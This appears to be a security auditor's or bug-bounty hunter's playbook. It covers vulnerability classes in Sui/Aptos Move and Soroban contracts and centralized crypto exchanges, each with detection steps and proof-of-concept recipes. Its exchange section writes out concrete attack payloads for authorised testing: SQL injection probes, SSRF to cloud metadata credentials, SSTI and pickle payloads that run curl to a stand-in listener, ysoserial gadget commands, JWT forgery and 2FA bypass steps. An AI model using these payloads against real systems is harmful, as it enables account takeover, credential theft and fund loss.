- **Where / trigger:** Any function that accepts a user-provided function type or friend module and passes `&mut Coin<T>`, `&mut Position`, or `&mut Vault` into it. Hooks, callbacks, and strategy pattern implementations in Move.
- **Edge angle:** The scenario: user deposits legitimate asset → protocol validates and passes `&mut asset` into user's strategy module → user's module swaps asset content with worthless coin → protocol returns and issues credit against now-worthless collateral. This is reentrancy's Move equivalent. Not caught by standard reentrancy checks (Move has no re-entrant calls in the traditional sense) but achieves the same economic outcome via the reference passing.
- **Detection steps:**
  1. `grep -rn "&mut" *.move` — find all mutable reference uses
  2. Filter to: mutable references passed as arguments to external or caller-supplied code
  3. After the external call returns: does the protocol re-validate the asset (amount, type, identity)?
  4. Can the external code modify the referenced value?
- **RUN-IT (PoC):** `sui move test`: implement a vault that calls `strategy.execute(&mut collateral, ...)`. In test: implement strategy that replaces `collateral` internals with a zero-value dummy. After strategy returns, vault issues a loan at original (pre-swap) collateral value. Assert: loan issued against zero collateral — protocol is insolvent.

---

### E16b.7 — Silent shift/overflow truncation in math libs (Cetus $223M)

- **Finds:** A wrong overflow guard on a bit-shift or multiply in a math/integer library silently truncates high bits, letting an attacker mint near-infinite liquidity / value for a 1-unit deposit
- **Where / trigger:** AMM/CLMM math libraries doing `n << k`, `full_mul`, or `checked_shlw`-style guards. The specific Cetus bug: `checked_shlw` used mask `0xffffffffffffffff << 192` (a near-ceiling value) instead of `1 << 192`, so any `n ∈ [2^192, 2^256−2^192]` PASSED the "overflow" check, then `n << 64` truncated the top 64 bits silently. Third-party libs like `integer-mate` are prime targets. Tick-math, liquidity-from-amount, sqrt-price conversions.
- **Edge angle:** This is THE headline Move exploit (Cetus CLMM, Sui, May 22 2025, ~$223M). It hid because: (1) it lived in a THIRD-PARTY math lib, not the protocol's own code — reviewers trust the dependency; (2) Move's compile-time type safety gives false confidence that arithmetic is safe (it is NOT — overflow aborts only on standard ops, not on a hand-rolled guard that's wrong); (3) **OtterSec flagged the IDENTICAL truncation class on the APTOS Cetus deployment in early 2023 (OS-CTS-ADV-00 CRIT `get_delta_b`), but the fix was NOT carried over when ported to Sui, and the reimplemented `checked_shlw` was never re-audited.** This is a textbook port-without-fix + new-function-not-re-verified — exactly E17.6/E17.3 territory.
- **Detection steps:**
  1. `grep -rn "<<\|shlw\|shl\|full_mul\|checked_" *.move` in both the protocol and its math dependencies
  2. For each shift/overflow guard: does the mask/bound actually catch the overflow? Compute the boundary by hand: does `1 << k` vs `MAX << k` matter here?
  3. Find the function's pre-fix history: was this math reviewed on a SIBLING deployment (Aptos vs Sui)? Did the fix port?
  4. Identify the economic amplifier: open a position in an ultra-narrow tick range, compute required deposit — does a crafted liquidity value collapse the deposit to ~1 unit?
- **RUN-IT (PoC):** `sui move test` with `test_scenario` (multi-tx): flash-borrow, open a position in a narrow tick range `[300000, 300200]`, supply crafted liquidity ≈ 2^113. Assert: required Token A deposit == 1 unit while credited liquidity ≈ 1.03e34. Drain pool reserves; assert pool balance → 0. (Belobog / Sui Fuzzer can fuzz the math lib boundary directly.)

---

### E16b.8 — `public(package) entry` visibility-bypass + unstake-not-bounded-by-balance

- **Finds:** Two distinct real-exploit footguns bundled: (a) `entry` is orthogonal to visibility — `public(package) entry fun` is package-private to Move calls YET still directly callable by ANYONE via a Programmable Transaction Block (PTB); (b) withdraw/unstake functions that don't bound the requested amount by the caller's actual staked balance
- **Where / trigger:** (a) `public(package) entry fun` or any `entry` modifier combined with a restricted visibility — grep for `entry` on functions intended to be internal. Found in a Wormhole Sui deployment. (b) `unstake`/`withdraw`/`redeem` functions: `let amt = requested; balance = balance - amt;` without `assert!(requested <= staked_balance)`.
- **Edge angle:** (a) EVM has no `entry` concept — auditors don't realize `entry` overrides the access intent of `public(package)`; the function looks internal but isn't. (b) The Thala exploit ($25.5M, Aptos, Nov 15 2024) was a **two-line patch deployed Nov 1 that omitted the unstake balance check** — "too small to review," shipped without tests. Attacker unstaked far beyond their (zero) balance. Both hide because they're in code paths assumed safe (internal visibility / a trivial patch).
- **Detection steps:**
  1. (a) `grep -rn "entry" *.move` — for each `entry` fn, ask: is it MEANT to be externally callable? If it's combined with `public(package)`/`public(friend)`, it's still PTB-callable — flag it
  2. (a) Build a PTB that calls the "internal" entry function directly; confirm it executes
  3. (b) `grep -rn "unstake\|withdraw\|redeem\|burn" *.move` — for each, confirm `assert!(amount <= user_balance)` precedes the subtraction
  4. (b) Check recently-deployed patches / small diffs specifically (Thala lesson: small patches skip review)
- **RUN-IT (PoC):** (a) Sui: write a PTB invoking a `public(package) entry` helper from an unrelated package; assert it succeeds (bypass confirmed). (b) `aptos move test`: stake 0, call `unstake(1000000)`; assert the call succeeds and credits 1M tokens the attacker never staked. Assert protocol balance drained.

---

### E16c — Soroban / Stellar

---

### E16c.1 — Instance storage unbounded growth DoS

- **Finds:** Contracts accumulating dynamic data (addresses, positions, orders) in a single instance storage key hits the 64 KB hard limit — all subsequent invocations fail because instance storage is loaded entirely on every call
- **Where / trigger:** Factory contracts storing child contract IDs in a `Vec` in instance storage. DEX contracts storing LP token pair addresses in a single instance-storage map. Any pattern that `push`es to an instance-stored collection on every user interaction.
- **Edge angle:** Soroban's 64 KB instance storage limit applies to the ENTIRE instance storage object, loaded atomically on every call. Developers coming from EVM expect storage to be key-addressed (you only pay for what you read). Soroswap quantified this: a `Vec<Address>` in instance storage DoSes at ~818 entries. The attacker cost is low (each push is a transaction, ~0.044 XLM fee), the impact is permanent and affects ALL users of the protocol.
- **Detection steps:**
  1. Read the Soroban contract source: find `env.storage().instance().get/set` calls
  2. Identify collections stored in instance storage: `Vec<T>`, `Map<K,V>` with dynamic keys
  3. Count: how many unique entries can exist? Is there an upper bound enforced?
  4. Calculate: 64 KB / (bytes per entry) = DoS threshold. For `Address` (32 bytes + overhead ≈ ~60 bytes), DoS at ~1000 entries
  5. Check: who can trigger new entries? If any user can (permissionless), DoS is trivially achievable
- **RUN-IT (PoC):** stellar-cli fork test: snapshot the deployed contract. Write a test script that calls the entry-creating function 900 times (via sequential transactions). After ~820 calls, attempt any other function invocation. Assert: all invocations fail with out-of-storage error. Measure cost to reach DoS threshold.

---

### E16c.2 — require_auth() on caller-supplied parameter, not stored admin

- **Finds:** `require_auth()` called on an address the CALLER provides as a function parameter rather than an address loaded from contract storage — attacker passes their own address as the "admin" parameter, satisfies their own auth, and gains admin-level access
- **Where / trigger:** `fn set_admin(env: Env, admin: Address) { admin.require_auth(); ... }` — any function where the address to-be-authorized is the same address passed by the caller. Common in: admin setup functions, oracle update functions, fee-setting functions.
- **Edge angle:** The Valkyri Security top-10-Soroban-hacks list ranks this as the #1 pattern. EVM reviewers check `msg.sender == admin` (correct) but in Soroban, `require_auth()` is called ON the address — if you call it on a caller-supplied address, the caller just signs for themselves. The distinction is subtle and reviewers from EVM backgrounds frequently miss it.
- **Detection steps:**
  1. `grep -rn "require_auth" *.rs` — all uses
  2. For each: what address is `require_auth()` called on?
  3. Is that address a FUNCTION PARAMETER or a value loaded from `env.storage()`?
  4. If parameter: the caller controls who they're claiming to be authorized as → privilege bypass
  5. Cross-check: is there a separate guard loading the real admin from storage and verifying equality first?
- **RUN-IT (PoC):** stellar-cli: deploy a contract with `fn set_config(env: Env, admin: Address, new_fee: u64) { admin.require_auth(); env.storage().instance().set(&Symbol::short("fee"), &new_fee); }`. Call `set_config` with your own address as `admin`. Assert: you set the protocol fee to 0 (or any value) without being the real admin. Attacker steals fees or disables them.

---

### E16c.3 — TTL/expiry as a (broken) nonce / replay boundary

> **⚠ PLATFORM FACTS — VERIFY BEFORE ANY VERDICT (this child was once internally inverted; corrected).** (1) `RestoreFootprintOp` restores an **archived PERSISTENT** entry — it is NOT a generic "extend any entry's TTL" op, and it does NOT apply to `temporary()` storage. (2) **TEMPORARY** entries that pass their TTL are GONE (read-as-absent) and are **NOT restorable.** (3) **PERSISTENT/instance** entries ARCHIVE and must be restored to read; the restore returns the ORIGINAL value (you cannot flip a persistent flag to default by waiting — see E16c.4). So "an attacker keeps a spent-nonce alive to enable replay" is BACKWARDS — keeping the record alive BLOCKS replay. The real bug below is the opposite direction.
- **Finds:** The REAL bug: a spent-nonce / spent-signature / one-time-use record stored in **`temporary()`** storage used as the replay guard. When that record's TTL passes, the record is GONE and the contract treats the nonce/signature as fresh again → **replay** (double-withdraw / double-vote / double-claim). The vulnerability is expiry ERASING the guard, not an attacker extending it.
- **Where / trigger:** Replay-prevention / one-time-use logic ("if a spent-record exists for this nonce → reject; else accept") where the spent-record lives in **temporary** storage (or any expirable tier) with no guarantee it outlives the window in which the signature/nonce is still acceptable. Governance one-shot actions, permit-style signatures, claim tickets.
- **Edge angle:** Soroban storage tiers have no EVM analogue (EVM mappings are permanent). A replay guard MUST live in **persistent** storage (or be otherwise un-erasable for as long as the signed message is acceptable). Confirm the tier at the `set` site; if the guard is persistent and the signed message has no independent expiry binding, there is NO bug here.
- **Detection steps:**
  1. Find the replay/one-time guard: where is a "spent nonce / used signature / consumed ticket" recorded?
  2. Determine the storage TIER of that record (`temporary()` vs `persistent()` vs `instance()`).
  3. If `temporary()`: does the guarded signature/nonce remain *acceptable* (no independent expiry bound into the signed payload) for LONGER than the record's TTL? If yes → after TTL the guard is gone → replay.
  4. Confirm there is no second, durable invalidation (a persistent consumed-set, or an expiry signed into the message itself).
- **RUN-IT (PoC):** soroban-sdk test: store the spent-nonce in `temporary()`; spend it once (accepted); advance the ledger past the record's TTL (`env.ledger().with_mut(|li| li.sequence_number += <past_ttl>)`); replay the SAME signature/nonce. Assert it is accepted the second time (bug). REQUIRED: prove the record is `temporary()` and that the signed message had no independent expiry.

---

### E16c.4 — Storage-durability / TTL-expiry misuse (Temporary vs Persistent vs Instance)

> **⚠ PLATFORM FACT — VERIFY BEFORE ANY VERDICT (this child previously taught a FALSE premise that produced 4 false HIGH/MED in one real run).** ONLY `temporary()` entries expire-to-absent (read as default/None after TTL). **`persistent()` (and `instance()`) entries ARCHIVE, they do NOT delete and they do NOT read as default** — accessing an archived persistent entry **ERRORS and requires a RestoreFootprintOp; the restore returns the ORIGINAL value** (verified at `soroban-env-host/src/storage.rs` `handle_maybe_expired_entry` → errors on `old_live_until < ledger_seq`). Therefore **you CANNOT flip a persistent `true`/nonce/flag to a default by waiting for TTL** — that is NOT a bug. The real bug is confined to TEMPORARY storage of security-relevant state. Do not rate a persistent-TTL "bypass" as a finding; it is a false positive.
- **Finds:** Security-relevant state placed in **`temporary()`** storage that expires after its TTL — the entry vanishes; on next access it reads as default/empty, re-opening an init path, zeroing a nonce/flag, or losing a balance. **(Persistent/instance entries are OUT — they archive-and-restore, not expire-to-default; see the platform-fact box above.)**
- **Where / trigger:** `env.storage().temporary().set(...)` for nonces, auth flags, balances, or config; long-lived invariants stored temporarily; no `extend_ttl` strategy. Any contract storing security-relevant data in **temporary** storage without ensuring TTL is extended on every access.
- **Edge angle:** Soroban's three storage tiers (temporary / persistent / instance) have no EVM analogue. For TEMPORARY storage the bug can fire after a time delay. **REQUIRED to confirm:** (1) prove the value is in `temporary()` (not persistent/instance) at the `set` site; (2) RUN the TTL-advance PoC below and show the guarded path actually re-opens. A reachability argument is NOT sufficient — RUN it.
- **Detection steps:**
  1. Classify every `env.storage().temporary().set(...)` call: is the stored value security-relevant (nonce, pause flag, admin address, balance, spend record, initialization sentinel)?
  2. For each temporary entry: trace the read path — what is the default value returned on miss (`None`, `0`, `false`)? Does that default re-enable a guarded action?
  3. Confirm whether `env.storage().temporary().extend_ttl(key, min_ttl_threshold, extend_to)` is called on every read — if not, the entry can expire mid-lifecycle
  4. Check `persistent()` entries for archival risk: are expensive restore calls required? Is the contract's restore path correct?
  5. Advance the ledger past TTL in tests and re-invoke — what behavior re-emerges?
- **RUN-IT (PoC):**

---

### E16c.5 — Custom-account `__check_auth` bypass

- **Finds:** A custom Soroban account contract whose `__check_auth` returns `Ok(())` without verifying the signature over the correct `signature_payload` / invocation context → anyone can authorize as that account, performing any action including fund transfers.
- **Where / trigger:** Custom Soroban accounts (smart wallets, multisig controllers, DAO treasury accounts); `fn __check_auth(signature_payload: Hash<Env>, signatures: Val, auth_contexts: Vec<Context>)` that skips verification, trusts caller-supplied data, fails to bind sig to payload+contexts, or has broken threshold logic. Factory contracts that deploy custom accounts with shared `__check_auth`.
- **Edge angle:** Account abstraction is native to Soroban — `__check_auth` is the entire auth surface for custom wallets and is bespoke per deployment. EVM auditors review `onlyOwner` modifiers on protocol contracts; they are not accustomed to reviewing the wallet contract's own verification logic. A single logic slip in `__check_auth` = full account takeover: every `require_auth()` call across all protocols the wallet interacts with is bypassed simultaneously. Valkyri Security's Soroban top-10 list cites custom-account logic as a primary attack surface.
- **Detection steps:**
  1. `grep -rn "__check_auth" src/` — identify all custom account implementations
  2. For each: does `__check_auth` verify the signature against `signature_payload`? Concretely: `env.crypto().ed25519_verify(&pubkey, &signature_payload.into(), &sig)` or equivalent
  3. Check threshold logic: for N-of-M multisig, does it count distinct valid signatures from the authorized-key set, or can one key satisfy multiple slots?
  4. Check `auth_contexts`: is the authorization scoped to the expected contract/function/arguments, or does the implementation accept blanket authorization for any invocation?
  5. Test: supply an empty or all-zero `signatures` argument; assert `__check_auth` returns an error
- **RUN-IT (PoC):**

---

### E16c.6 — SAC clawback / `auth_required` asset-trait composition

- **Finds:** A protocol holding a Stellar Asset Contract (SAC) token with `clawback` enabled → the issuer can unilaterally claw funds out of the protocol; or an `auth_required` token where the protocol address is de-authorized → all transfers from the protocol revert, bricking liquidations and withdrawals.
- **Where / trigger:** Protocols accepting arbitrary SAC assets as collateral or reserve without reading issuer account flags at deposit time. Classic Stellar assets (USDC, any issuer-managed token) wrapped as SACs where the issuer retains `clawback`, `auth_required`, and `freeze` control. Lending protocols, DEXes, and vaults that hold SAC-wrapped assets with no issuer-flag validation.
- **Edge angle:** SAC issuer flags (clawback / auth_required / freeze) have no EVM analogue — EVM tokens cannot be unilaterally clawed back at the asset layer without a function in the contract itself. A protocol that whitelists an SAC without checking issuer account flags unconditionally trusts the issuer never to exercise clawback or de-authorization. If `auth_required` is set and the protocol's trustline is later de-authorized, every `transfer` FROM the protocol fails — liquidations cannot execute, withdrawals are DoSed permanently, and the protocol becomes insolvent without a code bug.
- **Detection steps:**
  1. For each SAC asset the protocol accepts: query issuer account flags via Horizon: `curl "https://horizon.stellar.org/accounts/<issuer>"` → check `flags.auth_clawback_enabled`, `flags.auth_required`, `flags.auth_revocable`
  2. Model clawback: if issuer calls `ClawbackOp` on the protocol's trustline, the protocol balance drops — what happens to all open positions/claims?
  3. Model auth_required + de-authorization: if `SetTrustLineFlagsOp(CLEAR_AUTHORIZE)` revokes the protocol's authorization, all `transfer` calls fail — map every code path that transfers the asset out
  4. Check: does the protocol's deposit function verify issuer flags before accepting the asset? Is there a whitelist with explicit vetted assets?
  5. Test: simulate a `ClawbackOp` in a soroban fork test; assert that the protocol's balance is drained and open user claims are now undercollateralized
- **RUN-IT (PoC):**

---

### E16c.7 — Off-chain-signed-action replay (contract-verified signatures, not host auth)

- **Finds:** A contract that verifies off-chain cryptographic signatures itself — signed orders, signed intents, signed governance votes, meta-transaction relayers — without recording and consuming a per-signature nonce, allowing the same signed payload to be submitted any number of times.
- **Where / trigger:** Contracts implementing their own signature verification via `env.crypto().ed25519_verify(...)` or `env.crypto().secp256k1_recover(...)` OUTSIDE the Soroban host auth system. Off-chain-signed order books, meta-transactions, signed withdrawal authorizations, batched governance votes, and permit-style approvals that bypass `require_auth()`. Any pattern where a user signs a struct and a relayer submits it to the contract.
- **Edge angle:** Soroban's host **automatically enforces a one-time nonce on every `SorobanAuthorizationEntry`** when using `require_auth()` — replay of host-auth entries is NOT possible and flagging it as a bug generates false positives. This child applies ONLY when the contract **bypasses the host auth system entirely** and rolls its own crypto. EVM auditors familiar with EIP-712 `nonces[signer]++` patterns should look for the same absent pattern here. The host's built-in protection creates a false sense of security: developers assume "Soroban handles replay" and forget that their custom-sig path is unprotected.
- **Detection steps:**
  1. `grep -rn "ed25519_verify\|secp256k1_recover\|recover_key\|verify_sig\|verify_signature" src/` — find all non-host signature checks
  2. For each: is there a consumed-nonce map? `env.storage().*.get::<(Address, u64), bool>(&(signer, nonce))` checked before processing and set after?
  3. Check the signed struct: does it bind to a contract address, chain network passphrase, expiration ledger, AND a unique nonce for that signer?
  4. Is there a used-signature set or spent-hash set? If not → replayable by anyone who captured the original submission
  5. Test: submit the same signed payload twice in the same test; second should fail with a nonce/replay error
- **RUN-IT (PoC):**

---

### E16c.8 — Rust `overflow-checks` off / reachable `panic` (Soroban release profile)

- **Finds:** Release profile compiled without `overflow-checks = true` → arithmetic on `u64`/`i128`/`u128` wraps silently (mint/burn/accounting corruption); or a reachable `unwrap()`/`expect()`/array-index-out-of-bounds on attacker-controlled input → Wasm trap, permanently DoSing all contract invocations.
- **Where / trigger:** `Cargo.toml` `[profile.release]` missing `overflow-checks = true`; `i128`/`u128` arithmetic in AMM math, reward calculation, or fee accounting without `checked_add`/`checked_mul`; `unwrap()` or `expect()` on `Option`/`Result` derived from input-controlled maps or vectors; `vec[attacker_supplied_index]` without bounds check.
- **Edge angle:** Soroban compiles to WASM; overflow in WASM without `overflow-checks = true` wraps silently, unlike Move which aborts on overflow. Many Soroban developers assume "Rust is safe from overflow" — it is only safe in **debug** builds. The release profile is where the contract runs, and the default `soroban-sdk` template does NOT set `overflow-checks = true` in release. A single wrapped balance can yield free tokens or infinite minting. The `panic` variant is equally severe: a Wasm trap from an `unwrap()` on attacker-controlled data permanently disables the contract function for everyone until a migration is deployed.
- **Detection steps:**
  1. `grep -A5 '\[profile.release\]' Cargo.toml` — confirm `overflow-checks = true` is explicitly set; if absent → flag immediately regardless of other findings
  2. `grep -rn "\.unwrap()\|\.expect(\|panic!\|\[" src/` — enumerate all potential trap sites
  3. For each `unwrap`/`expect`: trace the value source — can attacker supply input that makes it `None`/`Err`? (map lookups by attacker-supplied key, external contract calls, vector indices)
  4. For `i128`/`u128` arithmetic in accounting paths: verify each multiply/add uses `checked_mul`/`checked_add`, or that `overflow-checks` would abort on overflow
  5. Build in release mode: `stellar contract build` → test boundary values in the release WASM via `stellar contract invoke --wasm target/wasm32-unknown-unknown/release/*.wasm`
- **RUN-IT (PoC):**

---

### E16d — External Web / CEX (HackenProof)

---

### E16d.1 — Race condition on one-time rewards/bonuses (HTTP/2 single-packet)

- **Finds:** One-time bonuses, referral credits, coupon redemptions, or welcome credits that can be claimed multiple times via concurrent requests — attacker fires N identical requests in a single TCP packet before any state update commits
- **Where / trigger:** POST endpoints for: `/redeem-coupon`, `/claim-bonus`, `/apply-referral`, `/withdraw-welcome-credit`. Any operation that reads a "claimed" flag, processes a reward, THEN sets the flag. CEX targets: Backpack Exchange, CEX.IO, Gate.io.
- **Edge angle:** HackenProof pays Critical–High for business logic flaws causing asset loss. Race conditions on bonuses directly cause platform financial loss (victim = platform/other users subsidizing the bonus). HTTP/2 single-packet attack eliminates network jitter, making previously "too fast for race" endpoints exploitable. Not caught by standard static analysis or code review — requires runtime testing. Low competition because most hunters don't implement single-packet properly.
- **Detection steps:**
  1. Map all bonus/credit endpoints via browser DevTools or Burp while going through normal user flow
  2. Check: does the server read "already claimed" status BEFORE or AFTER the credit is applied?
  3. Identify the flag-set transaction — is it in the same DB transaction as the credit grant?
  4. Use Burp Turbo Intruder: send 20 concurrent requests to the claim endpoint using HTTP/2 single-packet
  5. Check response bodies AND account balance after all requests resolve
- **RUN-IT (PoC):** Burp Suite Turbo Intruder (single-packet race): `POST /api/claim-bonus` × 20 requests, all identical, same session. Observe: if account balance increases by 20× the bonus value, the race is confirmed. Screenshot responses and balance before/after.

---

### E16d.2 — Negative/fractional quantity order manipulation

- **Finds:** Trading/withdrawal APIs that accept `amount` or `qty` as a user-controlled request parameter process negative values without server-side sign validation — results in balance increases on "buy" operations or net-credit on withdrawals
- **Where / trigger:** POST `/api/order`, `/api/withdraw`, `/api/transfer`. Any endpoint where the `amount` field is read from the request body and used in arithmetic on the server without a `> 0` assertion before processing.
- **Edge angle:** CEX exchange internals often have separate validation layers that drift from the execution layer. When a new order type or exchange feature is added, the validation may be incomplete for edge values. Negative quantities (reverse economic direction), fractional amounts below the minimum (round to beneficial value), and integer MAX values (wrap) are all under-tested.
- **Detection steps:**
  1. Capture normal order request in Burp
  2. Modify `amount` to `-1`, `-0.001`, `0`, `0.000001`, `9999999999999`
  3. Send modified requests; observe: does the server reject with a validation error, or process?
  4. Check account balance delta in each case
  5. Try fractional: if min order is 1 unit, send 0.6 — does server round up for fulfillment but bill at 0.6?
- **RUN-IT (PoC):** Burp Repeater: capture `POST /api/place-order {"side":"buy","amount":10,"price":100}`. Modify to `{"amount":-10}`. Send. If response is 200 and balance changes, confirm. Also try `{"amount":0.00001}` for rounding exploits.

---

### E16d.3 — IDOR on order/withdrawal records across accounts

- **Finds:** Order IDs, withdrawal IDs, or trade history IDs are sequential integers or guessable UUIDs — attacker enumerates `/api/orders/{id}` to read or modify another user's orders/withdrawals
- **Where / trigger:** REST API endpoints: `GET /api/orders/{id}`, `DELETE /api/orders/{id}`, `GET /api/withdrawals/{id}`. CEX trading APIs that use auto-increment IDs instead of UUIDs, or UUIDs predictable from timestamp+account.
- **Edge angle:** CEX platforms often prioritize performance over security, using integer IDs for internal order tracking. Cross-account IDOR that allows ORDER MODIFICATION (cancel, alter quantity) directly causes financial loss to another user. Read-only IDOR that exposes trade history is also High (competitive intelligence, PII exposure). HackenProof pays High–Critical for IDOR leading to asset loss.
- **Detection steps:**
  1. Place an order in your account; note the order ID (e.g., `order_id: 100042`)
  2. Create a second test account; place an order; note its ID (e.g., `100043`)
  3. From account 1, attempt `GET /api/orders/100043` — do you see account 2's order?
  4. From account 1, attempt `DELETE /api/orders/100043` — does account 2's order get cancelled?
  5. Test withdrawal IDs similarly
- **RUN-IT (PoC):** HTTP request via Burp: `DELETE /api/v1/orders/100043` with account 1's session cookie. Confirm account 2's order is now cancelled (check via account 2's session). Capture full HTTP request/response pair as evidence.

---

### E16d.4 — SSRF to cloud metadata / internal trading API

- **Finds:** Any CEX endpoint that accepts a URL or webhook callback address and fetches it server-side can be pointed at `http://169.254.169.254/` (AWS metadata) or internal microservices to extract credentials, API keys, or trigger internal trading actions
- **Where / trigger:** Webhook configuration endpoints, logo/avatar upload-by-URL features, market data feed configuration, payment gateway callback URLs. Also: any feature that accepts an IP or domain and makes a server-side HTTP request.
- **Edge angle:** CEX platforms have internal trading microservices often on private network ranges (10.x.x.x, 172.16.x.x). An SSRF that reaches an internal trading API can place orders, withdraw funds, or read balances without authentication. Cloud metadata SSRF extracts IAM credentials that can be used to access S3 (wallet keys), SQS (order queue), or RDS (account DB). HackenProof classifies SSRF to internal services as Critical.
- **Detection steps:**
  1. Find any URL-input fields (webhooks, logo URLs, data feeds)
  2. Set up a Burp Collaborator / interactsh listener
  3. Supply your listener URL — if the server fetches it, SSRF is confirmed
  4. Then try `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  5. Try common internal addresses: `http://10.0.0.1/`, `http://internal-api/`, `http://localhost:8080/`
  6. If CEX runs on AWS, try IMDSv1 endpoint directly
- **RUN-IT (PoC):** Configure webhook to `http://169.254.169.254/latest/meta-data/`. Trigger the webhook. If the server responds with AWS metadata (Access Key ID, Secret, Token) — Critical confirmed. Redact credentials in the report. Screenshot the response.

---

### E16d.5 — SQL injection on trading/withdrawal/search endpoints
- **Finds:** User input concatenated into a SQL query server-side → data exfiltration (balances, PII, API-key hashes), auth bypass, or balance/ledger write.
- **Where / trigger:** `GET /api/orders?symbol=`, `/search?q=`, withdrawal-history filters, admin reporting; ORDER BY / LIMIT injection; JSON fields passed to raw SQL.
- **Edge angle:** CEX backends are large polyglot systems; one un-parameterized internal service behind the API gateway is enough. §4 lists SQLi = Critical but v1 taught none. The highest-value target is the withdrawal-history filter or trade-search endpoint — a UNION-based SQLi there reaches the account-balance and API-key tables directly. Second-order SQLi (stored in a username/memo then rendered in an admin panel) often bypasses WAF rules that protect the public API.
- **Detection steps:** fuzz every parameter (incl. JSON keys, headers like X-Forwarded-For) with `'`, `" OR 1=1--`, time-based `;SELECT pg_sleep(5)--`; watch response-time + error deltas; test second-order (stored then rendered in admin).
- **RUN-IT (PoC):** Burp Repeater: `GET /api/orders?symbol=BTC' AND SLEEP(5)--` → 5s delay confirms; escalate to UNION-extract a benign row count. Redact real data.

### E16d.6 — RCE / command injection (upload, report-gen, webhook templating)

- **Finds:** Server-side execution of attacker-influenced input as code or shell command → full server compromise → access to wallet-signing keys, the order queue, and the account database.
- **Where / trigger:** File-upload processors (image/CSV/PDF converters, transcoding pipelines), report-export endpoints, SSTI in templated emails/webhooks, Java/Python deserialization endpoints, `exec`/`eval` in admin dashboards or internal tooling.
- **Edge angle:** RCE on a CEX backend reaches wallet-signing key material, the hot-wallet signing service, the order-matching queue, and the account database — the most direct path to Critical ($20,160 CEX.IO RCE tier; HackenProof §4). The under-tested surface is NOT the public REST API (usually well-protected by the WAF) but **internal microservices**: report-export endpoints, webhook delivery workers, and email-template renderers that process user-supplied data without the gateway's WAF. SSTI in Jinja2/Twig and Java deserialization via ysoserial CommonsCollections are the most common chains; they appear regularly in internal dashboards and support tooling that development teams consider "not user-facing."
- **Detection steps:**
  1. Map every file-upload endpoint (image, CSV, PDF, archive) — test magic-byte bypass (rename `.php.jpg`, supply valid image header + SSTI payload in EXIF metadata)
  2. SSTI probes in every user-controlled field rendered server-side: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `{7*7}` — look for `49` in the response or in a downstream email/notification
  3. Java deserialization: supply ysoserial CommonsCollections6 gadget chain with a DNS OOB callback as the serialized-object parameter
  4. Python pickle: `__reduce__` returning `os.system('curl http://<listener>')` in any endpoint accepting pickled data
  5. All probes: confirm OOB DNS/HTTP callback to a Burp Collaborator or interactsh listener before escalating to any destructive payload
- **RUN-IT (PoC):** SSTI: inject `{{''.__class__.__mro__[1].__subclasses__()[132].__init__.__globals__['os'].popen('curl http://<interactsh-listener>').read()}}` into a templated email-subject or report-name field; trigger the action; confirm OOB callback to your listener. Java deserialization: `java -jar ysoserial.jar CommonsCollections6 'curl http://<listener>' | base64` → supply as the serialized-object parameter. Do NOT run destructive payloads; OOB DNS callback is proof enough.

### E16d.7 — Auth / session / JWT bypass

- **Finds:** Authentication bypass → account takeover → unauthorized trading, withdrawal, and fund transfer on behalf of any victim user.
- **Where / trigger:** JWT `alg=none` / weak HMAC secret / missing `exp` / `kid` path-traversal to a known key; session fixation; predictable reset tokens; OAuth `redirect_uri` allowlist bypass / `state` fixation; password-reset host-header poisoning.
- **Edge angle:** CEX auth failures are disproportionately valuable because auth bypass = ATO = direct access to the withdrawal flow and trading engine — §4 Critical/High. The highest-yield class: **JWT `kid` header injection** (pointing to an attacker-controlled file path, e.g. `kid: "../../../../dev/null"` → verify with empty-string HMAC) and **OAuth `redirect_uri` wildcard bypass** (`redirect_uri=https://attacker.com/legit.callback.cex.io`) — both defeat standard WAF pattern-matching and are under-tested on CEX platforms that retrofit OAuth onto a legacy session system. Password-reset host-header poisoning is the most consistently under-tested: the reset link in the email contains the spoofed `Host:` domain, which the developer never notices in QA.
- **Detection steps:**
  1. Decode JWT (jwt.io): check `alg` — try `alg=none` (strip signature, keep trailing `.`); check for `exp` field
  2. If `alg=HS256`: crack with `hashcat -m 16500 <jwt_token> rockyou.txt`; if secret < 32 chars → sign arbitrary payload
  3. If `alg=RS256`: try switching to `HS256` using the server's public key as the HMAC secret (`python-jwt` or `jwt_tool`)
  4. `kid` injection: supply `"kid":"../../../../dev/null"` or `"kid":"/proc/self/fd/0"` — sign with empty-string secret; send to API
  5. OAuth: tamper `redirect_uri` → add path suffix, encoded chars, subdomains of an allowlisted domain; test `state` parameter reuse for CSRF; check for open-redirect chains in allowlisted domains
  6. Password reset: change `Host:` header to `attacker.com` in the reset request — check if the reset link in the victim's email contains `attacker.com`
- **RUN-IT (PoC):** Forge a JWT with `alg=none` for a victim user-id you own (second test account): `base64url({"alg":"none","typ":"JWT"}).base64url({"sub":"<victim_id>","exp":9999999999}).` (empty signature); call `GET /api/account/balance` with the forged token in `Authorization: Bearer`; assert you receive that account's data. Two owned test accounts required.

### E16d.8 — 2FA bypass

- **Finds:** Defeat the second factor → ATO / unauthorized withdrawal despite 2FA enrollment.
- **Where / trigger:** OTP brute-force (no rate-limit/lockout), response tampering (`{"mfa_verified":false}`→`true`), flow-skip (call post-2FA endpoint directly with a pre-2FA session token), backup-code enumeration, race on OTP verify, OTP reuse across endpoints.
- **Edge angle:** The highest-yield 2FA bypass on CEX platforms is the **flow-skip variant**: the 2FA gate is enforced on the UI-facing auth route (`POST /api/auth/verify-2fa`) but the downstream withdrawal-execute microservice trusts a session token issued pre-2FA — the session flag `mfa_passed: false` is never checked downstream. This architectural split (API gateway enforces 2FA; microservices trust the token) is common when 2FA is retrofitted onto a monolith. Most hunters brute the OTP; almost none test direct endpoint access with a pre-2FA session cookie.
- **Detection steps:**
  1. Rate-limit test: Turbo-Intruder brute-force the OTP endpoint with 10,000 sequential codes; observe lockout behavior
  2. Response tampering: intercept `POST /api/auth/verify-2fa` response in Burp; flip `"success":false` → `"success":true`; observe if the downstream session gains full-auth scope
  3. Flow-skip: log in (password step only, stop before 2FA); capture session cookie; immediately call `POST /api/withdrawal/confirm {"address":"<attacker_addr>","amount":"0.001"}` — observe if it proceeds without 2FA
  4. Backup-code entropy: note backup-code format and length; test if codes are invalidated after single use; test reuse across sessions
  5. OTP reuse: use a valid TOTP code; immediately resubmit the same code to a different 2FA-protected endpoint on the same session; observe if accepted
